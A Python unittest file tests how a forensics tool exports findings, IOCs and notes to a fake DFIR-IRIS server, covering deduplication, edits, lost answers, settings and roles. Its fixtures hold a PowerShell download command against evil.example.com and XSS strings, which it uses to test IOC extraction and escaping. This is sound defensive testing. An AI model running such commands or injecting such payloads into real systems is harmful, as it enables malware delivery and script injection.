"""DFIR-IRIS: what is sent, sending twice, edits made in IRIS, lost answers, settings and roles. A fake IRIS stands in.
python -m unittest tests.test_iris"""
import json
import os
import re
import tempfile
import unittest
import zipfile
from types import SimpleNamespace
from unittest import mock

os.environ.setdefault("SUNGUR_DATA", tempfile.mkdtemp(prefix="sungur-iris-"))
os.environ.setdefault("SUNGUR_ADMIN_PASSWORD", "test-only-not-default")

import duckdb  # noqa: E402
from fastapi import HTTPException  # noqa: E402

from app import auth, hxstore, ioc, iris, irisapi, irisclient, main, store, ti  # noqa: E402
from app.irisclient import IrisError  # noqa: E402

KEY = "k" * 40
PIN = "ab" * 32


def req(user="ayse"):
    return SimpleNamespace(state=SimpleNamespace(user=user))


class FakeIris:
    """The parts of IRIS that Sungur uses, with the behaviour seen on a real 2.4.29."""
    def __init__(self):
        self.version, self.db, self.calls, self.fail, self.all_iocs = "2.4.29", {}, [], {}, {}

    def _hit(self, name):
        self.calls.append(name)
        if name in self.fail:
            raise self.fail[name]

    def check_version(self):
        return irisclient.Client.check_version(SimpleNamespace(version=lambda: self.version))

    def customers(self): return [{"id": 2, "name": "Nordlicht Test GmbH"}]
    def templates(self): return [{"id": 1, "name": "IR plan", "description": ""}]
    def asset_types(self): return {"Windows - Server": 10, "Windows - Computer": 9, "Linux - Computer": 4, "Windows Account - AD": 12}
    def evidence_types(self): return {"Unspecified": 1, "Collection - Velociraptor": 31}
    def analysis_statuses(self): return {"Unspecified": 1, "Done": 6}

    def cases(self):
        self._hit("cases")
        return [{k: c[k] for k in ("id", "name", "customer", "state", "closed", "writable", "description")}
                for c in self.db.values() if c["visible"]]

    def new(self, name="x", description="", visible=True, writable=True):
        cid = len(self.db) + 2
        self.db[cid] = {"id": cid, "name": f"#{cid} - {name}", "customer": "Nordlicht Test GmbH", "state": "Open", "closed": False,
                        "writable": writable, "description": description, "visible": visible, "iocs": set(), "events": {}, "assets": [], "ev": [], "folders": [], "notes": {}}
        return cid

    def add_case(self, name, description, soc_id, customer, template=None):
        self.asked = (name, soc_id, customer, template)
        self._hit("add_case")
        return self.new(name, description)

    def assets(self, cid): return self.db[cid]["assets"]

    def add_asset(self, cid, body):
        self._hit("add_asset")
        assert body["analysis_status_id"], "IRIS hides an asset without an analysis status"
        self.db[cid]["assets"].append({**body, "asset_id": len(self.db[cid]["assets"]) + 1})
        return len(self.db[cid]["assets"])

    def evidences(self, cid): return self.db[cid]["ev"]

    def add_evidence(self, cid, body):
        self._hit("add_evidence")
        self.db[cid]["ev"].append({**body, "id": len(self.db[cid]["ev"]) + 1})
        return len(self.db[cid]["ev"])

    def ioc_types(self): return {"md5": 90, "sha1": 111, "sha256": 113, "ip-any": 76, "ip-dst": 77, "ip-src": 79, "domain": 20, "url": 141, "filename": 37, "file-path": 36, "regkey": 109, "email": 22}
    def tlps(self): return {"red": 1, "amber": 2, "green": 3, "clear": 4, "amber+strict": 5}
    def categories(self): return {"Unspecified": 1, "Execution": 5, "Persistence": 6, "Command and Control": 13}
    def iocs(self, cid): return [{**i, "ioc_type": "x"} for i in self.all_iocs.values() if i["ioc_id"] in self.db[cid]["iocs"]]

    def add_ioc(self, cid, body):
        self._hit("add_ioc")
        i = self.all_iocs.setdefault((body["ioc_value"], body["ioc_type_id"]), {**body, "ioc_id": len(self.all_iocs) + 1})
        self.db[cid]["iocs"].add(i["ioc_id"])
        return i

    def events(self, cid): return [{"event_id": k, "event_content": e["event_content"]} for k, e in self.db[cid]["events"].items()]
    def event(self, cid, eid): return dict(self.db[cid]["events"][eid])

    def add_event(self, cid, body):
        assert re.fullmatch(r"\d{4}-\d\d-\d\dT\d\d:\d\d:\d\d\.\d{6}", body["event_date"])
        eid = len(self.db[cid]["events"]) + 1
        self.db[cid]["events"][eid] = body
        self._hit("add_event")  # an error here comes after IRIS saved the event
        return eid

    def update_event(self, cid, eid, body):
        self._hit("update_event")
        self.db[cid]["events"][eid] = body

    def folders(self, cid):
        c = self.db[cid]
        return [{"id": i + 1, "name": n, "notes": [{"id": k, "title": v["note_title"]} for k, v in c["notes"].items() if v["dir"] == i + 1]}
                for i, n in enumerate(c["folders"])]

    def add_folder(self, cid, name):
        self.db[cid]["folders"].append(name)
        return len(self.db[cid]["folders"])

    def note(self, cid, nid): return self.db[cid]["notes"][nid]

    def add_note(self, cid, folder, title, content):
        self._hit("add_note")
        nid = len(self.db[cid]["notes"]) + 1
        self.db[cid]["notes"][nid] = {"note_title": title, "note_content": content, "dir": folder}
        return nid

    def update_note(self, cid, nid, title, content):
        self._hit("update_note")
        self.db[cid]["notes"][nid].update(note_title=title, note_content=content)


class Base(unittest.TestCase):
    def setUp(self):
        store.init(), hxstore.init(), iris.init(), ioc.init(), ti.init()
        with store.db() as c:
            for t in ("cases", "investigations", "audit", "iris_settings", "iris_links", "iris_items", "iris_jobs", "iris_declined", "iocs", "ti_cache"):
                c.execute(f"DELETE FROM {t}")
        iris.save_settings(url="https://iris.example.com", pin=PIN, key=KEY)
        self.iris, self.filled = FakeIris(), set()
        for p in (mock.patch.object(iris, "client", lambda: self.iris),
                  mock.patch.object(auth, "has_role", lambda u, r: {"viewer": 0, "analyst": 1, "admin": 2}[r] <= {"ayse": 1, "root": 2}.get(u, 0))):
            p.start()
            self.addCleanup(p.stop)
        self.iid = store.new_investigation("Case one", "a.zip")
        self.a = self.case("PC-1", "a" * 64, "pc-1")

    def case(self, host, sha, host_id, name="a.zip", iid=None, marks=(), release="Microsoft Windows Server 2022"):
        path = store.EVIDENCE / sha[:12] / name
        path.parent.mkdir(parents=True, exist_ok=True)
        with zipfile.ZipFile(path, "w") as z:
            z.writestr("collection_context.json", "{}")
        cid = store.cases_for_evidence(iid or self.iid, path, "velociraptor", None, evidence_sha256=sha, evidence_size=1000)[0]
        d = store.case_dir(cid)
        d.mkdir(parents=True, exist_ok=True)
        con = duckdb.connect(str(d / "case.duckdb"))
        con.execute("CREATE TABLE case_info(key VARCHAR, value VARCHAR)")
        con.execute("INSERT INTO case_info VALUES('host', ?)", (json.dumps(
            {"hostname": host, "release": release, "ip_address": "192.0.2.7:49698", "fqdn": f"{host}.corp.example"}),))
        con.close()
        store.update_case(cid, status="done", host=host, host_id=host_id, facts=json.dumps({"collected": "2026-12-10 11:57:02 UTC"}),
                          summary=json.dumps({"levels": {"high": 3, "low": 1}}))
        main.save_analyst(cid, {"marks": {f"n:{i}": {"node": "n", "row_id": i, "label": "Prefetch", "level": "high", "tags": [], "note": "",
                                                     "ts": "2026-12-10T10:00:00", "summary": m, "title": m, "verdict": v,
                                                     "db": main.db_stamp(cid)} for i, (m, v) in enumerate(marks)}, "promoted": []})
        return cid

    def mark(self, cid, *rows, ts="2026-12-10 10:00:00.250000"):
        """Marked rows with their evidence: (verdict, title, mitre, row)."""
        if cid not in self.filled:  # the rows stay the same when a mark changes
            self.filled.add(cid)
            self.fill(cid, rows)
        main.save_analyst(cid, {"marks": {f"n:{i}": {
            "node": "n", "row_id": i, "label": "Commands", "level": "high", "tags": ["c2"], "note": "", "ts": ts, "summary": row[:500],
            "title": title, "verdict": v, "hash": f"h{title}", "db": main.db_stamp(cid)} for i, (v, title, _, row) in enumerate(rows)}, "promoted": []})

    def fill(self, cid, rows):
        con = duckdb.connect(str(store.case_dir(cid) / "case.duckdb"))
        con.execute('CREATE TABLE IF NOT EXISTS nodes(id VARCHAR, "table" VARCHAR, label VARCHAR, "group" VARCHAR, hide VARCHAR, status VARCHAR, note VARCHAR, count BIGINT)')
        con.execute("DELETE FROM nodes")
        con.execute("INSERT INTO nodes(id, \"table\", label) VALUES('n', 'rows', 'Commands')")
        con.execute("CREATE OR REPLACE TABLE rows(row_id BIGINT, cmd VARCHAR, extra VARCHAR)")
        con.execute("CREATE OR REPLACE TABLE findings(node VARCHAR, row_id BIGINT, mitre VARCHAR, level VARCHAR, suppressed BOOLEAN)")
        for i, (_, _, mitre, row) in enumerate(rows):
            con.execute("INSERT INTO rows VALUES(?, ?, ?)", (i, row, None))
            con.execute("INSERT INTO findings VALUES('n', ?, ?, 'high', FALSE)", (i, mitre))
        con.close()

    def events(self, iid=None): return [i for i in iris.build(iid or self.iid)[1] if i["kind"] == "event"]

    def preview(self, iid=None): return irisapi.preview(iid or self.iid, req())

    def send(self, iid=None, picks=None, **target):
        d = self.preview(iid)
        picks = picks or [irisapi.Pick(key=i["key"], hash=i["hash"]) for i in d["items"] if i["state"] != "sent"]
        irisapi.send(iid or self.iid, irisapi.SendReq(items=picks, **target), req())
        self.assertTrue(iris.work_once())
        job = iris.last_job(iid or self.iid)
        return job, {r["title"]: r["state"] for r in job["results"]}

    NEW = {"name": "Case one", "customer": 2, "template": 1, "ticket": "INC-1"}


class Building(Base):
    def test_items(self):
        self.case("PC-1", "b" * 64, "pc-1", "b.zip", marks=[("evil.exe", "confirmed"), ("fine.exe", "benign")])
        _, items, pending = iris.build(self.iid)
        self.assertEqual([i["kind"] for i in items], ["asset", "evidence", "evidence", "event", "note", "note"])  # one host, two files
        self.assertEqual(pending, [])
        asset = items[0]["body"]
        self.assertEqual((asset["asset_name"], asset["asset_ip"], asset["asset_domain"], asset["type"]),
                         ("PC-1", "192.0.2.7", "corp.example", "Windows - Server"))
        self.assertEqual((items[1]["body"]["acquisition_date"], items[1]["body"]["file_hash"]), ("2026-12-10T11:57:02", "a" * 64))
        self.assertEqual(items[3]["title"], "evil.exe")  # only suspicious and confirmed go
        self.assertNotIn("fine.exe", json.dumps(items))
        self.assertIn("3 high, 1 low", items[4]["body"]["content"])

    def test_hunt_zip_is_one_evidence_entry(self):
        self.case("PC-2", "a" * 64, "pc-2")
        _, items, _ = iris.build(self.iid)
        ev = [i for i in items if i["kind"] == "evidence"]
        self.assertEqual(len(ev), 1)
        self.assertIn("`PC-1`, `PC-2`", ev[0]["body"]["file_description"])

    def test_two_computers_with_one_name(self):
        self.case("pc-1", "b" * 64, "other", "b.zip")
        self.assertEqual([i["title"] for i in iris.build(self.iid)[1] if i["kind"] == "asset"], ["PC-1", "pc-1 (2)"])

    def test_unfinished_collections_wait(self):
        store.update_case(self.case("PC-9", "c" * 64, None, "c.zip"), status="running", host="PC-9")
        _, items, pending = iris.build(self.iid)
        self.assertEqual(pending, ["PC-9"])
        self.assertFalse([i for i in items if "PC-9" in i["title"] or i["title"] == "c.zip"])

    def test_evidence_text_stays_in_its_code_block(self):
        for s in ("```\n<script>", "a ` b", "``````", "`", "x\x00y\u202egpj.exe"):
            f = iris.fence(s)
            ticks = re.match("`+", f)[0]
            self.assertEqual(f.count(ticks), 2, s)
            self.assertNotIn("\x00", f)
            self.assertNotIn("\u202e", f)
            self.assertNotIn("\n", iris.code(s))
        # Showdown handles these tags before code blocks (seen in IRIS 2.4.29)
        self.assertNotRegex(iris.fence("<pre><CODE>a</code></pre>") + iris.code("<code>"), r"(?i)</?(pre|code)")

    def test_times(self):
        self.assertEqual(iris.utc("2026-12-11T15:54:16.802Z"), "2026-12-11T15:54:16")
        self.assertEqual(iris.utc("2026-12-11T15:54:16+03:00"), "2026-12-11T12:54:16")
        self.assertIsNone(iris.utc("soon"))
        self.assertIsNone(iris.utc(None))


class Events(Base):
    EVIL = "powershell iwr http://evil.example.com:8080/a.ps1 -o x; ping 8.8.4.4; ping 10.1.2.3; SHA256=" + "C" * 64 + ",IMPHASH=" + "d" * 32

    def test_event(self):
        self.mark(self.a, ("confirmed", "Download", "T1059.001", self.EVIL))
        e = self.events()[0]
        b = e["body"]
        self.assertEqual((e["title"], b["date"], b["category"], b["host"]), ("Download", "2026-12-10T10:00:00.250000", "Execution", "PC-1"))
        self.assertEqual(b["iocs"], ["8.8.4.4", "c" * 64, "evil.example.com"])
        self.assertIn("cmd: " + self.EVIL, b["raw"])
        self.assertEqual(b["tags"], "sungur,confirmed,c2")
        self.assertNotIn("evil", next(i for i in iris.build(self.iid)[1] if i["key"] == "note:pc-1")["body"]["content"])  # not twice

    def test_without_a_time_it_stays_in_the_note(self):
        self.mark(self.a, ("suspicious", "history line", "", self.EVIL), ts=None)
        items = iris.build(self.iid)[1]
        self.assertFalse([i for i in items if i["kind"] == "event"])
        self.assertIn("history line", next(i for i in items if i["key"] == "note:pc-1")["body"]["content"])
        self.assertIn("ioc:evil.example.com", [i["key"] for i in items])

    def test_time_from_the_row(self):
        t = "2026-12-10 10:00:00"
        self.assertEqual(iris._own_time("conn_events", {"Event Time": t}), t)
        self.assertEqual(iris._own_time("evtx_security", {"Creation Time": t}), t)
        self.assertIsNone(iris._own_time("files", {"Creation Time": t, "Mtime": t, "created": t}))

    def test_event_log_row_without_a_finding(self):
        m = {"id": "x", "title": "evtx_security row 7", "node": "evtx_security", "row_id": 7, "node_label": "Security", "summary": "", "note": "",
             "verdict": "confirmed", "level": "high", "tags": [], "files": ["a.zip"], "ts": "2026-12-10 10:00:00", "mitre": "",
             "row": {"event_identifier": "4720", "source_name": "Security-Auditing"}}
        self.assertEqual(iris._event("h", "PC-1", m, [])["title"], "Event 4720, Security-Auditing")

    def test_same_row_in_two_collections_is_one_event(self):
        b = self.case("PC-1", "b" * 64, "pc-1", "b.zip")
        self.mark(self.a, ("suspicious", "Download", "", "x y"))
        self.mark(b, ("confirmed", "Download", "", "x y"))
        e, = self.events()
        self.assertEqual(e["body"]["tags"], "sungur,confirmed,c2")
        self.assertIn("a.zip, b.zip", e["body"]["source"])

    def test_indicators(self):
        get = ioc.indicators
        self.assertEqual(get({"a": '["x", {"b": "\\n8.8.4.4:443"}]'}), {"8.8.4.4": "ip"})  # inside stored JSON
        self.assertEqual(get({"QueryName": "evil.example.com."}), {"evil.example.com": "domain"})
        self.assertEqual(get({"hostname": "evil.example.com"}, "hx_dnslookup"), {"evil.example.com": "domain"})
        self.assertEqual(get({"imphash": "a" * 32, "md5": "B" * 32, "sha1": "da39a3ee5e6b4b0d3255bfef95601890afd80709"}), {"b" * 32: "hash"})
        for row in ({"hostname": "pc-1.example.com"}, {"url": "http://srv.corp.example/x"}, {"url": "http://printer.local/"}, {"url": "http://intranet/"},
                    {"ip": "10.1.2.3"}, {"ip": "fe80::1"}, {"file_version": "26.3.0.1"}, {"t": "Version=26.3.0.1"}, {"t": "1.2.3.4.5"}, {"t": "a.exe"}):
            self.assertEqual(get(row, "n", "corp.example"), {}, row)

    def test_ioc_text_names_no_customer(self):
        ti.cache_put("8.8.4.4", "abuseipdb", "ip", "ok", {"source": "abuseipdb", "found": True, "abuse_confidence_score": 0, "total_reports": 0})
        self.mark(self.a, ("confirmed", "Download", "", self.EVIL))
        iocs = {i["title"]: i for i in iris.build(self.iid)[1] if i["kind"] == "ioc"}
        text = json.dumps(list(iocs.values()))
        for private in ("PC-1", "corp.example", "Case one", "a.zip"):
            self.assertNotIn(private, text)
        self.assertEqual((iocs["8.8.4.4"]["body"]["ioc_description"], iocs["8.8.4.4"]["tick"]), ("AbuseIPDB score 0. Added from Sungur.", False))
        self.assertTrue(iocs["c" * 64]["tick"])

    def test_no_working_tags_or_empty_lines(self):
        bad = "<img src=x onerror=alert(1)>\n\n\n![x](http://evil.example/a.png)\r\n\r\n</code><!-- ```"
        self.mark(self.a, ("confirmed", bad, "", bad))
        e, = self.events()
        self.assertNotRegex(e["title"] + e["body"]["content"] + e["body"]["source"], r"<[a-zA-Z/!?]")
        self.assertNotIn("\n\n", e["body"]["content"])  # IRIS cuts there
        self.assertIn("<img", e["body"]["raw"])  # shown in a form field only
        self.assertNotRegex(iris.flat("a\n<IMG x> </b> <!-- <?"), r"<[a-zA-Z/!?]|\n")

    def sent(self):
        self.mark(self.a, ("confirmed", "Download", "T1059", self.EVIL))
        self.send(new=self.NEW)
        cid = iris.link(self.iid)["iris_case"]
        return cid, self.iris.db[cid]

    def test_links_and_order(self):
        self.mark(self.a, ("confirmed", "Download", "T1059", self.EVIL))
        picks = [irisapi.Pick(key=i["key"], hash=i["hash"], tlp="red" if i["title"] == "8.8.4.4" else "", type="ip-dst" if i["title"] == "8.8.4.4" else "")
                 for i in reversed(self.preview()["items"])]  # the order of the page does not matter
        job, states = self.send(picks=picks, new=self.NEW)
        self.assertEqual((job["state"], set(states.values())), ("done", {"created"}))
        c = self.iris.db[iris.link(self.iid)["iris_case"]]
        self.assertEqual((c["events"][1]["event_assets"], sorted(c["events"][1]["event_iocs"])), ([1], [1, 2, 3]))
        self.assertIn(("8.8.4.4", 77), self.iris.all_iocs)
        self.assertEqual(self.iris.all_iocs["8.8.4.4", 77]["ioc_tlp_id"], 1)
        self.assertEqual({i["state"] for i in self.preview()["items"]}, {"sent"})

    def test_nothing_twice(self):
        cid, c = self.sent()
        before = repr(self.iris.db)
        with store.db() as d:
            d.execute("DELETE FROM iris_items")
        _, states = self.send()
        self.assertEqual((set(states.values()), repr(self.iris.db)), ({"exists"}, before))

    def test_event_saved_but_answered_with_an_error(self):
        self.iris.fail["add_event"] = IrisError(400, "Error while saving linked assets")
        cid, c = self.sent()
        c["events"][1]["event_assets"] = []
        self.iris.fail.clear()
        self.assertEqual(self.send()[1], {"Download": "exists"})
        self.assertEqual((len(c["events"]), c["events"][1]["event_assets"]), (1, [1]))  # completed, not doubled

    def test_update_until_edited(self):
        cid, c = self.sent()
        c["events"][1]["event_category_id"] = 6  # what an edit in IRIS looks like
        self.mark(self.a, ("suspicious", "Download", "T1059", self.EVIL))
        self.assertEqual(self.send()[1], {"Download": "skipped"})
        self.assertEqual(c["events"][1]["event_category_id"], 6)
        c["events"].clear()
        self.assertEqual(self.send()[1], {"Download": "skipped"})  # deleted in IRIS: not brought back
        self.assertEqual(c["events"], {})

    def test_update_keeps_a_chosen_category(self):
        self.mark(self.a, ("confirmed", "Download", "T1059", self.EVIL))
        self.send(picks=[irisapi.Pick(key=i["key"], hash=i["hash"], category="Command and Control" if i["kind"] == "event" else "")
                         for i in self.preview()["items"]], new=self.NEW)
        c = self.iris.db[iris.link(self.iid)["iris_case"]]
        self.assertEqual(c["events"][1]["event_category_id"], 13)
        self.mark(self.a, ("suspicious", "Download", "T1059", self.EVIL))
        self.assertEqual(self.send()[1], {"Download": "updated"})
        self.assertEqual((c["events"][1]["event_category_id"], c["events"][1]["event_tags"]), (13, "sungur,suspicious,c2"))

    def test_no_longer_marked(self):
        cid, c = self.sent()
        self.assertEqual(self.preview()["unmarked"], [])
        self.mark(self.a, ("benign", "Download", "T1059", self.EVIL))
        self.assertEqual((self.preview()["unmarked"], len(c["events"])), ([1], 1))

    def test_ioc_known_from_another_customer_is_not_changed(self):
        self.iris.all_iocs["evil.example.com", 20] = {"ioc_id": 9, "ioc_value": "evil.example.com", "ioc_type_id": 20, "ioc_tlp_id": 1, "ioc_description": "theirs"}
        self.mark(self.a, ("confirmed", "Download", "", self.EVIL))
        job, _ = self.send(new=self.NEW)
        r, = [r for r in job["results"] if r["title"] == "evil.example.com"]
        self.assertIn("its text and TLP stay", r["message"])
        self.assertEqual(self.iris.all_iocs["evil.example.com", 20]["ioc_description"], "theirs")
        self.assertFalse(hasattr(irisclient.Client, "update_ioc"))

    def test_unticked_stays_unticked(self):
        self.mark(self.a, ("confirmed", "Download", "", self.EVIL))
        self.send(picks=[irisapi.Pick(key=i["key"], hash=i["hash"]) for i in self.preview()["items"] if i["title"] != "evil.example.com"], new=self.NEW)
        left = {i["title"]: i.get("tick") for i in self.preview()["items"] if i["state"] == "new"}
        self.assertEqual(left, {"evil.example.com": False})
        self.send()  # ticked by hand
        self.assertEqual(iris.declined(self.iid), set())

    def test_unticked_host_and_bad_choices(self):
        self.mark(self.a, ("confirmed", "Download", "", self.EVIL))
        items = self.preview()["items"]
        by = {i["kind"]: i for i in items}
        for bad in ({"tlp": "white"}, {"type": "sha1"}):
            with self.assertRaises(HTTPException):
                irisapi.send(self.iid, irisapi.SendReq(items=[irisapi.Pick(key=by["ioc"]["key"], hash=by["ioc"]["hash"], **bad)], new=self.NEW), req())
        job, _ = self.send(picks=[irisapi.Pick(key=by["event"]["key"], hash=by["event"]["hash"])], new=self.NEW)
        self.assertIn("not linked", job["results"][0]["message"])


class Sending(Base):
    def test_new_case_then_nothing_twice(self):
        job, states = self.send(new=self.NEW)
        self.assertEqual((job["state"], set(states.values())), ("done", {"created"}))
        self.assertEqual(self.iris.asked, ("Case one", "INC-1", 2, 1))
        self.assertEqual({i["state"] for i in self.preview()["items"]}, {"sent"})
        before = repr(self.iris.db)
        with store.db() as c:
            c.execute("DELETE FROM iris_items")  # as if the job had been cut off
        _, states = self.send()
        self.assertEqual(set(states.values()), {"exists"})
        self.assertEqual(repr(self.iris.db), before)

    def test_answer_to_the_new_case_got_lost(self):
        def lost(*a):
            FakeIris.add_case(self.iris, *a)
            raise IrisError(0, "timed out")
        self.iris.add_case = lost
        job, _ = self.send(new=self.NEW)
        self.assertEqual((job["state"], len(self.iris.db)), ("done", 1))

    def test_failing_template_never_makes_a_second_case(self):
        """IRIS saves the case, then the template fails and nobody gets access to it."""
        def half(name, desc, *a):
            self.iris.new(name, desc, visible=False)
            raise IrisError(400, "Error creating case - check server logs")
        self.iris.add_case = half
        job, _ = self.send(new=self.NEW)
        self.assertEqual(job["state"], "failed")
        self.assertIn("look in IRIS", job["message"])
        for c in self.iris.db.values():  # an IRIS admin gives Sungur access: the next send finds it by its reference
            c["visible"] = True
        job, _ = self.send(new=self.NEW)
        self.assertEqual((job["state"], len(self.iris.db)), ("done", 1))

    def test_note_updates_until_someone_edits_it(self):
        self.send(new=self.NEW)
        cid = iris.link(self.iid)["iris_case"]
        store.update_case(self.a, notes="first look")
        _, states = self.send()
        self.assertEqual(states, {"Host PC-1": "updated"})
        nid = next(k for k, n in self.iris.db[cid]["notes"].items() if n["note_title"] == "Host PC-1")
        self.assertIn("first look", self.iris.db[cid]["notes"][nid]["note_content"])
        self.iris.db[cid]["notes"][nid]["note_content"] = "mine now"
        store.update_case(self.a, notes="second look")
        _, states = self.send()
        self.assertEqual((states, self.iris.db[cid]["notes"][nid]["note_content"]), ({"Host PC-1": "skipped"}, "mine now"))
        del self.iris.db[cid]["notes"][nid]
        self.assertEqual(self.send()[1], {"Host PC-1": "skipped"})  # deleted in IRIS: not brought back

    def test_two_investigations_in_one_case(self):
        self.send(new=self.NEW)
        cid = iris.link(self.iid)["iris_case"]
        two = store.new_investigation("Case two", "b.zip")
        self.case("PC-2", "b" * 64, "pc-2", "b.zip", iid=two)
        job, states = self.send(two, case=cid)
        self.assertEqual(set(states.values()), {"created"})
        self.assertEqual(len(self.iris.db[cid]["notes"]), 4)

    def test_one_refused_item_does_not_stop_the_rest(self):
        self.iris.fail["add_asset"] = IrisError(400, "Data error")
        job, states = self.send(new=self.NEW)
        self.assertEqual((job["state"], states["PC-1"], states["a.zip"]), ("failed", "failed", "created"))
        self.iris.fail.clear()
        self.assertEqual(self.send()[1], {"PC-1": "created"})

    def test_connection_lost_stops_the_job(self):
        self.iris.fail["add_evidence"] = IrisError(0, "IRIS not reachable")
        job, states = self.send(new=self.NEW)
        self.assertEqual((job["state"], states), ("failed", {"PC-1": "created"}))
        with store.db() as c:
            self.assertEqual(c.execute("SELECT items FROM iris_jobs").fetchone()[0], "[]")  # no texts kept
        self.iris.fail.clear()
        self.assertEqual((self.send()[0]["state"], len(self.iris.db)), ("done", 1))

    def test_other_versions_are_refused(self):
        self.iris.version = "3.0.0"
        with self.assertRaises(HTTPException) as e:
            self.preview()
        self.assertIn("not supported", e.exception.detail)


class Api(Base):
    def test_checks_before_sending(self):
        items = self.preview()["items"]
        ok = [irisapi.Pick(key=items[0]["key"], hash=items[0]["hash"])]
        readonly = self.iris.new("other", writable=False)
        for body, code in (({"items": ok}, 400), ({"items": [], "new": self.NEW}, 400), ({"items": ok, "case": readonly}, 400),
                           ({"items": ok, "new": {**self.NEW, "customer": 99}}, 400), ({"items": ok, "new": {**self.NEW, "name": " "}}, 400),
                           ({"items": ok, "new": {**self.NEW, "template": 99}}, 400),
                           ({"items": [irisapi.Pick(key=ok[0].key, hash="old")], "new": self.NEW}, 409)):
            with self.assertRaises(HTTPException) as e:
                irisapi.send(self.iid, irisapi.SendReq(**body), req())
            self.assertEqual(e.exception.status_code, code, body)
        self.assertFalse(iris.work_once())
        irisapi.send(self.iid, irisapi.SendReq(items=ok, new=self.NEW), req())
        with self.assertRaises(HTTPException) as e:  # a second click
            irisapi.send(self.iid, irisapi.SendReq(items=ok, new=self.NEW), req())
        self.assertEqual(e.exception.status_code, 409)

    def test_asset_choices(self):
        it = self.preview()["items"][0]
        self.send(picks=[irisapi.Pick(key=it["key"], hash=it["hash"], type="Windows - Computer", compromise="compromised")], new=self.NEW)
        a = next(iter(self.iris.db.values()))["assets"][0]
        self.assertEqual((a["asset_type_id"], a["asset_compromise_status_id"]), (9, 1))

    def test_roles(self):
        for call in (lambda: irisapi.preview(self.iid, req("viewer1")), lambda: irisapi.unlink(self.iid, req("viewer1")),
                     lambda: irisapi.send(self.iid, irisapi.SendReq(items=[]), req("viewer1")),
                     lambda: irisapi.test(req()), lambda: irisapi.remove(req()),
                     lambda: irisapi.save(irisapi.SettingsReq(url="https://x.example", pin=PIN), req())):
            with self.assertRaises(HTTPException) as e:
                call()
            self.assertEqual(e.exception.status_code, 403)

    def test_settings(self):
        out = irisapi.save(irisapi.SettingsReq(url="https://iris.example.com/", pin=PIN.upper(), key="n" * 40), req("root"))
        self.assertNotIn("n" * 40, json.dumps(out))
        self.assertNotIn("n" * 40, json.dumps(hxstore.list_audit()))
        self.assertNotEqual(iris.setting("key"), "n" * 40)
        self.assertEqual(hxstore.decrypt(iris.setting("key")), "n" * 40)
        irisapi.save(irisapi.SettingsReq(url="https://iris.example.com", pin="cd" * 32), req("root"))  # new certificate, same server
        with self.assertRaises(HTTPException):  # the key must not travel to another server
            irisapi.save(irisapi.SettingsReq(url="https://evil.example.com", pin=PIN), req("root"))
        for url in ("http://iris.example.com", "https://iris.example.com/case", "https://a:b@iris.example.com", "iris"):
            with self.assertRaises(HTTPException):
                irisapi.save(irisapi.SettingsReq(url=url, pin=PIN, key=KEY), req("root"))

    def test_link_shown_and_forgotten(self):
        self.send(new=self.NEW)
        shown = main.investigations()[0]["iris"]
        self.assertEqual(shown["url"], f"https://iris.example.com/case?cid={shown['id']}")
        irisapi.unlink(self.iid, req())
        self.assertIsNone(main.investigations()[0]["iris"])


class Http(unittest.TestCase):
    """Client.call: certificate pin and IRIS's answers."""
    def call(self, status, body, cert=b"cert"):
        import hashlib
        conn = mock.MagicMock()
        conn.sock.getpeercert.return_value = cert
        conn.getresponse.return_value = SimpleNamespace(status=status, read=lambda n: body)
        with mock.patch.object(irisclient.http.client, "HTTPSConnection", return_value=conn):
            try:
                return irisclient.Client("https://i.example", hashlib.sha256(b"cert").hexdigest(), KEY).call("GET", "/x", 5)
            finally:
                self.conn = conn

    def test_pin(self):
        with self.assertRaises(IrisError) as e:
            self.call(200, b"", cert=b"another")
        self.assertIn("certificate changed", str(e.exception))
        self.conn.request.assert_not_called()  # the key never left

    def test_answers(self):
        self.assertEqual(self.call(200, b'{"status":"success","data":[1]}'), [1])
        for status, body, code, text in ((400, b'{"status":"error","message":"Data error","data":{"asset_name":["exists"]}}', 400, "asset_name: exists"),
                                         (401, b'{"status":"error","message":"no"}', 401, "refused the API key"),
                                         (502, b"<html>", 0, "unexpected answer"), (404, b"<html>", 404, "unexpected answer")):
            with self.assertRaises(IrisError) as e:
                self.call(status, body)
            self.assertEqual(e.exception.status, code)
            self.assertIn(text, str(e.exception))
            self.assertNotIn(KEY, str(e.exception))


if __name__ == "__main__":
    unittest.main()
